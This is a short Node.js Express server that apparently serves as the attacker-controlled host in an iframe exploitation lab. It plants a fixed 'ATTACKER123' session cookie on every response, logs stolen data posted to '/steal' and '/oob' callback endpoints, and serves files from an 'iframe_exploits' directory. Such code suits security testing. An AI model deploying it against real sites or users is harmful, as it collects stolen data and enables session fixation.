const express = require('express');
const path = require('path');
const app = express();
const PORT = 4000;

app.use(express.json());

// Set a session cookie for all responses
app.use((req, res, next) => {
  res.cookie('sessionid', 'ATTACKER123', { httpOnly: true, secure: true });
  next();
});

// Log POST /steal payloads
app.post('/steal', (req, res) => {
  console.log('[/steal] Payload:', req.body);
  res.status(204).end();
});

// Log POST /oob payloads
app.post('/oob', (req, res) => {
  console.log('[/oob] OOB Callback:', req.body);
  res.status(204).end();
});

// Serve shared attacker assets (so index.html is identical across origins)
const sharedAttackerDir = path.join(__dirname, '..', 'iframe_exploits');
app.use(express.static(sharedAttackerDir));

app.listen(PORT, () => {
  console.log(`http://iframelabs.untrusted.com:4000 server is running.`);
});